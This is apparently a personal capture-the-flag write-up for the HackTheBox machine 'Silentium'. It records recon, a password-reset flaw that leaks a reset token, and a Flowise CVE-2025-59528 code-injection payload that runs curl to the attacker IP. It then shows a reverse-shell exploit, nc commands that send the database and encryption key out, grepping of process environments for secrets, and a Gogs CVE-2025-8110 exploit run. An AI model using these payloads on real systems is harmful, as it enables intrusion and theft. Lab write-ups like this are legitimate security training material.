# Silentium

> Imported from `/mnt/hgfs/CTF/HTB/Silentium.pdf`
> Category: `misc`

## Page 1

Port Scan
 ┌──(kali㉿kali)-[~/HTB]
 └─$ nmap -sV -A -T4 10.129.30.114 -o port_scan
 Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-14 15:20 -0400
 Nmap scan report for 10.129.30.114
 Host is up (0.088s latency).
 Not shown: 998 closed tcp ports (reset)
 PORT STATE SERVICE VERSION
 22/tcp open ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol
 2.0)
 | ssh-hostkey:
 | 256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
 |_ 256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
 80/tcp open http     nginx 1.24.0 (Ubuntu)
 |_http-server-header: nginx/1.24.0 (Ubuntu)
 |_http-title: Did not follow redirect to http://silentium.htb/
 Device type: general purpose|router
 Running: Linux 5.X, MikroTik RouterOS 7.X
 OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7
 cpe:/o:linux:linux_kernel:5.6.3
 OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
 Network Distance: 2 hops
 Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

 TRACEROUTE (using port 110/tcp)
 HOP RTT      ADDRESS
 1 84.04 ms 10.10.14.1
 2 84.19 ms 10.129.30.114

 OS and Service detection performed. Please report any incorrect results at
 https://nmap.org/submit/ .
 Nmap done: 1 IP address (1 host up) scanned in 21.17 seconds



Foot Hold

## Page 2

[Apr 14, 2026 - 19:40:55 (UTC)] exegol-HtbArena Silentium ffuf -c -u
  http://silentium.htb/ -H "Host: FUZZ.silentium.htb" -w
  /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -
  -fs 178




Manually found /register

## Page 3

Seems don't work by frontend, try with curl


  curl -X POST "http://staging.silentium.htb/api/v1/auth/register" \
  -H "Content-Type: application/json" \
  -H "x-request-from: internal" \
  -H "Origin: http://staging.silentium.htb" \
  -H "Referer: http://staging.silentium.htb/signup" \
  -d '{
     "fullName": "Mario Rossi",
     "email": "velid@velid.com",
     "password": "Password1!",
     "confirmPassword": "Password1!"
  }'




By network tab we identified /api/v1/login try to fuzz apis

## Page 4

[Apr 14, 2026 - 19:58:49 (UTC)] exegol-HtbArena Silentium ffuf -c -u
  http://staging.silentium.htb/FUZZ -w
  /usr/share/wordlists/seclists/Discovery/Web-Content/api/api-endpoints.txt --fs
  3142




We have identified many apis, save them.


  api/v1/account/user/register


Retry curl:


  curl -X POST "http://staging.silentium.htb/api/v1/register" \
  -H "Content-Type: application/json" \

## Page 5

-H "x-request-from: internal" \
  -d '{
     "fullName": "Mario Rossi",
     "email": "velid@velid.com",
     "password": "Password1!",
     "confirmPassword": "Password1!"
  }'


Still invalid token:




By silentium.htb under Leadership page we have Ben, try reset his passowrd, intercepting with
burp:

## Page 6

curl -X POST "http://staging.silentium.htb/api/v1/account/forgot-password" \
-H "Content-Type: application/json" \
-H "Accept: application/json, text/plain, */*" \
-d '{
   "user": {
     "email": "ben@silentium.htb",
}'


HTTP/1.1 201 Created
Server: nginx/1.24.0 (Ubuntu)
Date: Tue, 14 Apr 2026 20:17:46 GMT
Content-Type: application/json; charset=utf-8
Content-Length: 579
Connection: keep-alive
Access-Control-Allow-Origin: http://staging.silentium.htb
Vary: Origin
Access-Control-Allow-Credentials: true
ETag: W/"243-xDn6HujgRrw0cvgNte5DKapnByA"

{
    "user": {
        "id": "e26c9d6c-678c-4c10-9e36-01813e8fea73",
        "name": "admin",
        "email": "ben@silentium.htb",
        "credential":
"$2a$05$6o1ngPjXiRj.EbTK33PhyuzNBn2CLo8.b0lyys3Uht9Bfuos2pWhG",
        "tempToken":

## Page 7

"7W1Z6KxQMvDEqgjmQge7KQ4uBp2IP3G7ARlFbk77SHRFmu4EnrQoTWzw1zT7W4ue",
          "tokenExpiry": "2026-04-14T20:32:46.172Z",
          "status": "active",
          "createdDate": "2026-01-29T20:14:57.000Z",
          "updatedDate": "2026-04-14T20:17:46.000Z",
          "createdBy": "e26c9d6c-678c-4c10-9e36-01813e8fea73",
          "updatedBy": "e26c9d6c-678c-4c10-9e36-01813e8fea73"
      },
      "organization": {},
      "organizationUser": {},
      "workspace": {},
      "workspaceUser": {},
      "role": {}
  }


  $2a$05$6o1ngPjXiRj.EbTK33PhyuzNBn2CLo8.b0lyys3Uht9Bfuos2pWhG


Let's try to use that tempToken to reset the password, recover again the token and then push
this request:


  curl -X POST "http://staging.silentium.htb/api/v1/account/reset-password" \
  -H "Content-Type: application/json" \
  -H "Accept: application/json, text/plain, */*" \
  -d '{
     "user": {
       "email": "ben@silentium.htb",
       "tempToken":
  "U78muxSEJ7hTGQX72Mlxfa2fCIWAtl6ESwzJeAgVQ71gP4r2lVI8TmoByx8nbQAw",
       "password": "MyPassword123"
     }
  }'

## Page 8

that Flowise app has a # CVE-2025-59528




Copy the JWT from browser:

## Page 9

Intercept the response to:


  POST /api/v1/auth/login HTTP/1.1
  Host: staging.silentium.htb
  User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101
  Firefox/140.0
  Accept: application/json, text/plain, */*
  Accept-Language: en-US,en;q=0.5
  Accept-Encoding: gzip, deflate, br
  Content-Type: application/json
  x-request-from: internal
  Content-Length: 56
  Origin: http://staging.silentium.htb
  Connection: keep-alive
  Referer: http://staging.silentium.htb/signin
  Cookie:
  token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6ImUyNmM5ZDZjLTY3OGMtNGMxMC0
  5ZTM2LTAxODEzZThmZWE3MyIsInVzZXJuYW1lIjoiYWRtaW4iLCJtZXRhIjoiODhhOGI0MmVkNGRjY
  jg2ZDFhM2Y4YmQzNzA1ZWNlMGE6Y2QxOTg3ZjVlNjFkZjZjMTBjMjUxM2YxZTVhOTg1YTgxY2RmNWR
  kM2Y0MWIzMDY5ODY5Njk5YzZhMGU3ZjIxZTUwMzYyYThkMTE0NjZjMDhiMGQ5MjVkYWY4ZjEyOGNkN
  DVhZGY5ZjRkM2RjYTQ3YTdjZjk4NDI5NGY1ZTg2OTg5MGE1NTMwMGE5YTMwNGRkMjc3YTU0MWE5MDl
  hYWNjOSIsImlhdCI6MTc3NzM4OTQ0NCwibmJmIjoxNzc3Mzg5NDQ0LCJleHAiOjE3Nzc0MTEwNDQsI
  mF1ZCI6IkFVRElFTkNFIiwiaXNzIjoiSVNTVUVSIn0.w_q4reQZR_6ZjrvwinmEQJxqQmF9Iv1mzGy
  8ST97u9U;
  refreshToken=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6ImUyNmM5ZDZjLTY3OGMt
  NGMxMC05ZTM2LTAxODEzZThmZWE3MyIsInVzZXJuYW1lIjoiYWRtaW4iLCJtZXRhIjoiMWMwYmNmMD
  I1ZTE1MjkwYzEwNTA5N2NiMWFiZjRmNWM6MDY3NmNkYzg5MTZjODVlMGNmNmFiN2RkNWNjYzQ1N2Q5
  MWZhMDAxZWUzMjYzNWQ5NTFlMzk4YTQ3YzZmYmZlNDBkMjk2Y2VlYWVkY2U3NGRmODQxYzNlNDViZm
  YxYjU2ZTAzM2E2OWU5OTdmOWJjYmY4NzlhZTAwN2U5YTYxODZiOThlZTYzODU5MDRmZDBmZDM1MzQ5
  YmVmNDA5NTkzZSIsImlhdCI6MTc3NzM4OTQ0NCwibmJmIjoxNzc3Mzg5NDQ0LCJleHAiOjE3Nzk5OD
  E0NDQsImF1ZCI6IkFVRElFTkNFIiwiaXNzIjoiSVNTVUVSIn0.iAvfMKYu5crLjMJ2-
  -1ZHJWYXKoX3Yd0wE-2wmjLgMA; connect.sid=s%3AChbtKFPoY18zXgOIlg-
  CzDQlkumQLb5y.rZM5jEQtj1KYHGTmvaWjpDtPq2YAkc2akshimK9ROpk

## Page 10

Priority: u=0

 {"email":"ben@silentium.htb","password":"MyPassword123"}




 curl -X POST "http://staging.silentium.htb/api/v1/node-load-method/customMCP"
 \
 -H "Content-Type: application/json" \
 -H "Authorization: Bearer
 eeyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6ImUyNmM5ZDZjLTY3OGMtNGMxMC05ZTM2
 LTAxODEzZThmZWE3MyIsInVzZXJuYW1lIjoiYWRtaW4iLCJtZXRhIjoiMWRiODBmOTNiOTlkM2IxZD
 c0YTY2M2JkMjQzMzgwMGI6NmUwMjRlMjFhZWU4OWJmZTI4NDRkMjczOTM4ZmNjYTJlOGUxNzMzMzY3
 YjE4Mzg0MmRiMzM3NTdjMWE0YzkyYmQ5ZDBkNmUxODhhYjI5MWJhODcyMGYyNWMzZmUyM2FkNjQzZT
 k1ZjdhNmE4ODAyMmJlZTU3ZDRkMDcxMGQ0Zjc2NWQ2MWNjOGVjNGIzZGJlMDNhOWIwYmFkNzU4ODFj
 ZSIsImlhdCI6MTc3NzM5MDAwNCwibmJmIjoxNzc3MzkwMDA0LCJleHAiOjE3Nzc0MTE2MDQsImF1ZC
 I6IkFVRElFTkNFIiwiaXNzIjoiSVNTVUVSIn0.4mBnPEwaOT6QZd-SPwvHvM1c-
 OZXRbOK4QzVemKeAD4" \
 -H "x-request-from: internal" \
   -d '{
     "loadMethod": "listActions",
     "inputs": {
       "mcpServerConfig": "({x:(function(){const cp =
 process.mainModule.require(\"child_process\");cp.execSync(\"curl
 10.10.14.184:8000\");return 1;})()})"
     }
   }'


CVE-2025-59528-POC

## Page 11

[Apr 28, 2026 - 15:36:16 (UTC)] exegol-htb2 CVE-2025-59528-POC python3
  exploit.py -t http://staging.silentium.htb --mode revshell --lhost
  10.10.15.154 --lport 9091 --email "ben@silentium.htb" --password
  "MyPassword123"




Go to ~/.flowise


  ~/.flowise   nc -w 3 10.10.15.154 9092 < database.sqlite
  ~/.flowise   nc -w 3 10.10.15.154 9092 < encryption.key

## Page 12

[Apr 28, 2026 - 15:41:48 (UTC)] exegol-htb2 Silentium   nc -lvnp 9092 >
database.sqlite
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::9092
Ncat: Listening on 0.0.0.0:9092
Ncat: Connection from 10.129.42.27.
Ncat: Connection from 10.129.42.27:45585.
[Apr 28, 2026 - 15:42:20 (UTC)] exegol-htb2 Silentium   nc -lvnp 9092 >
encryiption.key
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::9092
Ncat: Listening on 0.0.0.0:9092
Ncat: Connection from 10.129.42.27.
Ncat: Connection from 10.129.42.27:42351.

## Page 13

/usr/share
strings /proc/$(pgrep -f flowise)/environ 2>/dev/null | grep -i
"secret\|key\|pass"
env | grep -i flowise
printenv | grep -i secret/usr/share # FLOWISE_PASSWORD=F1l3_d0ck3r
JWT_AUTH_TOKEN_SECRET=AABBCCDDAABBCCDDAABBCCDDAABBCCDDAABBCCDD
SECRETKEY_PATH=/root/.flowise
SMTP_PASSWORD=r04D!!_R4ge
JWT_REFRESH_TOKEN_SECRET=AABBCCDDAABBCCDDAABBCCDDAABBCCDDAABBCCDD
/usr/share # /usr/share # /usr/share # FLOWISE_PASSWORD=F1l3_d0ck3r
FLOWISE_USERNAME=ben
DATABASE_PATH=/root/.flowise
SECRETKEY_PATH=/root/.flowise
/usr/share #

## Page 14

From netstat -tulnp:




Forward port 8025:


  [Apr 30, 2026 - 10:02:03 (UTC)] exegol-htb2 Silentium   ssh -L
  3000:localhost:8025 ben@silentium.htb

## Page 15

In port 3001:

## Page 16

staging-v2-code.dev.silentium.htb


https://github.com/zAbuQasem/gogs-CVE-2025-8110/tree/main




  [Apr 30, 2026 - 14:05:57 (UTC)] exegol-htb2 gogs-CVE-2025-8110 git config --
  global user.email "vel@vel.vel"
  [Apr 30, 2026 - 14:06:01 (UTC)] exegol-htb2 gogs-CVE-2025-8110 git config --
  global user.name "vel"
  [Apr 30, 2026 - 14:06:05 (UTC)] exegol-htb2 gogs-CVE-2025-8110 python3 CVE-
  2025-8110.py -u http://staging-v2-code.dev.silentium.htb -lh 10.10.15.154 -lp
  9091
